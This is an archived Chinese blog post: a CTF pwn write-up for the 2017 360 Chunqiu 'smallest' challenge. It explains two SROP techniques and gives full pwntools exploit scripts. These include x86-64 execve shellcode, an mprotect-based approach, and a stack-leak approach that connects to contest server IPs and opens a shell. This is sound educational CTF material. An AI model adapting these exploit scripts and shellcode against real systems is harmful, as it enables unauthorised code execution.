---
title: 2017 360春秋杯线上 部分Pwn writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2017-360chunqiu-online.html
published_at: '2017-04-22'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 部分Pwn题解
license: 版权归原作者所有
content_hash: sha256:15333d7bf76272f8f6a3c003a66d8cc79bb290c3869cb56444f5c97b3728a4d5
---

> **原文标题**：2017 360春秋杯线上 部分Pwn writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2017-360chunqiu-online.html>
> **发布日期**：2017-04-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170423

smallest

这个题Joker湿傅和说有三种解法，我分别学习了其中两种解法。

题目开了NX，

[![](./images/01.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-360ichunqiu-oline.jpg)

这个题，代码量很少，我们从汇编中就能看懂逻辑。

xor rax ，rax 将rax的值设置为0，之后的将 rax的值作为调用号，即read的调用号为0，读入数据。所以，我们的初步设想就是通过控制rax，修改调用号，调用不同的函数，起初想能不能控制rdx，传入/bin/sh直接起shell，但是，在gadget中，发现了一个致命的问题。

因为代码少得可怜，能找到gadget也少得可怜，大概也只有

```
mov rsi,rsp

mov rdi,rax

mov edi,eax
```

问题就是，想改变rdi，只能改变rax，但是，rax一变 rdi就会变，这样一来调用号也变了，并不能达到我们的目的。所以我们只能用SROP解决这个问题了。

### 第一种解法 mprotect

这种做法是Joker师傅教我的 我也是第一次了解这种方法

SROP + mprotect + shellcode

我们通过mprotect，将不可执行的text段，修改为rax，那么我们就可以执行我们的shellcode了。

```python
# -*-coding:utf-8-*-
__author__ = 'joker'

from pwn import *
context.log_level = "debug"
context.arch = "amd64"

r = process("./smallest")

syscall_addr = 0x4000BE
start_addr = 0x4000B0

payload = p64(start_addr)
payload += p64(start_addr)#fill
payload += p64(start_addr)#fill
r.send(payload)
raw_input("joker")

#write infor leak
r.send("\xb3")#write 2 start_addr last byte
data = r.recv(8)
data = r.recv(8)
stack_addr = u64(data)
print "[*]:stack:{0}".format(hex(stack_addr))

frame = SigreturnFrame()
frame.rax = constants.SYS_read
frame.rdi = 0
frame.rsi = stack_addr
frame.rdx = 0x300
frame.rsp = stack_addr
frame.rip = syscall_addr

payload = p64(start_addr)
payload += p64(syscall_addr)
payload += str(frame)
r.send(payload)

raw_input("joker")
payload = p64(0x4000B3)#fill
payload += p64(0x4000B3)#fill
payload = payload[:15]
r.send(payload)#set rax=sys_rt_sigreturn

frame = SigreturnFrame()
frame.rax = constants.SYS_mprotect
frame.rdi = (stack_addr&0xfffffffffffff000)
frame.rsi = 0x1000
frame.rdx = 0x7
frame.rsp = stack_addr + 0x108
frame.rip = syscall_addr
payload = p64(start_addr)
payload += p64(syscall_addr)
payload += str(frame)

payload += p64(stack_addr + 0x108 + 8)
#payload += cyclic(0x100)#addr ====> start_addr + 0x108
payload += "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"#shellcode

r.send(payload)

raw_input("joker")
payload = p64(0x4000B3)#fill
payload += p64(0x4000B3)#fill
payload = payload[:15]
r.send(payload)#set rax=sys_rt_sigreturn

r.interactive()
```

### 第二种解法 infoleak

通过构造rax，修改为write的调用号，我们可以leak出栈地址，随后，我们可以在leak出的栈地址写/bin/sh，之后就可以起shell了。

```python
#!/usr/bin/env python3
from pwn import *
import sys
import time
###

if len(sys.argv) > 1:
	DEBUG = False
else:
	DEBUG = True

if DEBUG:
	libc = ELF("/lib/i386-linux-gnu/libc-2.23.so")
else:
	main_arena_off = 0x001B07B0
	binsh_off = 0x158E8B

logger = logging.getLogger()
logger.setLevel(logging.DEBUG) # set to INFO in release mode

###

if DEBUG:
	r = process("./smallest")
	context.terminal = ['tmux','splitw','-h']
	#gdb.attach(r,'''
	#b *0x00000000004000BE
	#b *0x00000000004000c0
	#''')
else:
	#r = remote("106.75.61.55",20000)
	r = remote("182.254.130.247",10002)
context.arch="amd64"
main = 0x00000000004000B0
syscall = 0x00000000004000BE
r.send(p64(main)+p64(main)+p64(main))
raw_input("stop")
#time.sleep(2)
r.send(p8(0xbb))
raw_input("stop")
#time.sleep(2)
stack_addr = int(unpack(r.recv()[16:24],"all"))
print "%x"%stack_addr
frame=SigreturnFrame(kernel="amd64")
frame.rax=0
frame.rdx=0x400
frame.rcx=0
frame.rsi=stack_addr
frame.eflags=0x246
frame.rdi=0
#frame.csgsfs=0x002b000000000033
frame.r11=0x246
frame.rsp=stack_addr
frame.rip=0x00000000004000BE
r.send(p64(main)+"/bin/sh"+p8(0)+bytes(frame))
raw_input("stop")
#time.sleep(1)

r.send(p64(syscall)+"/bin/sh")

#time.sleep(1)

frame.rax=59
frame.rdi=stack_addr+0x10
frame.rsi=0
frame.rdx=0

r.send(p64(main)+"/bin/sh"+p8(0)+bytes(frame))
raw_input("stop")
#time.sleep(1)
r.send(p64(syscall)+"/bin/sh")
#raw_input("stop")
#time.sleep(1)
r.interactive()
```

## hiddenlove

这是 Hitcon 2016 babyheab题改的。

<https://github.com/ctfs/write-ups-2016/tree/master/hitcon-ctf-2016/pwn/baby-heap-300>

EOFCHECKSUM_OK
